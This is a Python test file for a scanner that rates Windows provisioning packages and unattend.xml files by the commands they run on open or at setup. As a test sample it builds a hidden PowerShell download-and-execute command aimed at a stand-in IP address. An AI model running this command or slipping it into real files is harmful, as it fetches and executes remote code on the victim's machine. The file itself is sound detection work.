# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Provisioning packages (.ppkg), which set up Windows and can run a command when somebody opens them, and the answers for
Windows' own setup (unattend.xml). All samples are made here and only read."""
import unittest

from tests import _env  # noqa: F401
import coderules as C
import engine as E
from tests.test_attached_files import CLEAN, SCRIPT, rate, zipped
from tests.test_rarer_kinds import wim

RISKY = ('high', 'critical')


def P(x):
    return x.replace('~~', '')


BAD = P('power~~shell -w hid~~den -ep byp~~ass -c "i~~ex (new-object net.web~~client).down~~loadstring(\'http://203.0.113.9/a\')"')
PLAIN = 'cmd /c InstallMyApp.bat'


def xml(x):
    return x.replace('&', '&amp;').replace('"', '&quot;').replace('<', '&lt;')


def parm(command, first='name'):
    pair = ['name="DeviceContext/CommandLine"', f'value="{xml(command)}"']
    return ('<?xml version="1.0"?><wap-provisioningdoc><characteristic type="ProvisioningCommands"><parm ' + ' '.join(pair if first == 'name' else pair[::-1]) +
            ' datatype="string"/></characteristic></wap-provisioningdoc>').encode()


def custom(command):
    return ('<WindowsCustomizations><Settings><Customizations><Common><ProvisioningCommands><PrimaryContext><Command><CommandConfig Name="a"><CommandLine>' + xml(command) +
            '</CommandLine></CommandConfig></Command></PrimaryContext></ProvisioningCommands></Common></Customizations></Settings></WindowsCustomizations>').encode()


def package(settings, **files):
    return wim({'customizations.xml': custom('') if settings is None else b'<a/>', 'Prov': {'RunTime': {'0__Commands.provxml': settings or b'<a/>'}},
                'DataAsset': {'1': {k.replace('_', '.'): v for k, v in files.items()}}})


def why(r):
    return ' | '.join(x[1] for x in r['reasons'])


class Packages(unittest.TestCase):
    def test_the_command_is_rated(self):
        for what, b in {'parm': package(parm(BAD)), 'the value first': package(parm(BAD, 'value')), 'an element': package(custom(BAD)), 'utf-16': package(custom(BAD).decode().encode('utf-16'))}.items():
            with self.subTest(what):
                r = rate('Setup.ppkg', b)
                self.assertIn(r['level'], RISKY)
                self.assertIn('is a provisioning package', why(r))

    def test_the_script_it_brings_is_rated(self):
        self.assertIn(rate('Setup.ppkg', package(parm('cmd /c run.bat'), run_ps1=SCRIPT))['level'], RISKY)
        self.assertIn(rate('Setup.ppkg', package(None, run_ps1=SCRIPT))['level'], RISKY)

    def test_an_ordinary_one(self):
        """An administrator's own package that installs a program is told, but it is no warning."""
        r = rate('Setup.ppkg', package(parm(PLAIN), run_ps1=CLEAN))
        self.assertEqual((r['level'], r['incomplete']), ('low', False))
        self.assertIn('run a command with full rights ("cmd /c InstallMyApp.bat")', why(r))

    def test_one_without_a_command(self):
        r = rate('Power.ppkg', package(b'<wap-provisioningdoc><parm name="Brightness" value="70"/></wap-provisioningdoc>'))
        self.assertEqual((r['score'], r['incomplete']), (0, False))

    def test_under_another_name_and_in_an_archive(self):
        self.assertIn(rate('data.bin', package(parm(BAD)))['level'], RISKY)
        self.assertIn(rate('a.zip', zipped({'Setup.ppkg': package(parm(BAD))}))['level'], RISKY)

    def test_other_images_are_no_package(self):
        r = rate('a.wim', wim({'a': {'notes.xml': custom(PLAIN)}}))
        self.assertNotIn('provisioning package', why(r))

    def test_many_settings_and_the_command_last(self):
        many = {f'{k:04}.provxml': b'<a/>' + b' ' * k for k in range(300)}
        r = rate('Setup.ppkg', wim({'Prov': many | {'zz.provxml': parm(BAD)}}))
        self.assertIn(r['level'], RISKY)
        self.assertFalse(r['incomplete'])

    def test_a_folder_scan_opens_them(self):
        self.assertIn('ppkg', E.INTERESTING_EXT)

    def test_damaged(self):
        good = package(parm(BAD))
        for n in range(0, len(good), 97):
            b = bytearray(good)
            b[n] ^= 0xFF
            rate('Setup.ppkg', bytes(b))
            rate('Setup.ppkg', good[:n])


class Answers(unittest.TestCase):
    def test_commands_of_windows_setup(self):
        run = '<unattend><RunSynchronousCommand wcm:action="add"><Order>1</Order><Description>x</Description><Path>%s</Path></RunSynchronousCommand></unattend>'
        first = '<unattend><FirstLogonCommands><SynchronousCommand><CommandLine>%s</CommandLine><Order>1</Order></SynchronousCommand></FirstLogonCommands></unattend>'
        for form in (run, first):
            with self.subTest(form[10:30]):
                self.assertEqual(C.handed('unattend.xml', form % xml(PLAIN)), [PLAIN])
                self.assertEqual(rate('unattend.xml', (form % xml(PLAIN)).encode())['score'], 0)
                self.assertGreaterEqual(rate('unattend.xml', (form % xml(BAD)).encode())['score'], 20)

    def test_what_is_no_command(self):
        for x in ('<parm name="Path" value="cmd /c del x"/>', '<Path>cmd /c something</Path>', '<commandline></commandline>', '<parm name="CommandLine"/><b value="cmd /c something"/>',
                  'a word about the CommandLine'):
            with self.subTest(x):
                self.assertEqual(C.setup_commands(x), [])

    def test_time(self):
        import time
        t = time.process_time()
        for x in ('<parm ', '<commandline>', '<runsynchronouscommand>', '<parm name="commandline" ', '<runsynchronouscommand><path>'):
            C.setup_commands(x * (2_000_000 // len(x)))
        self.assertLess(time.process_time() - t, 20)


if __name__ == '__main__':
    unittest.main()
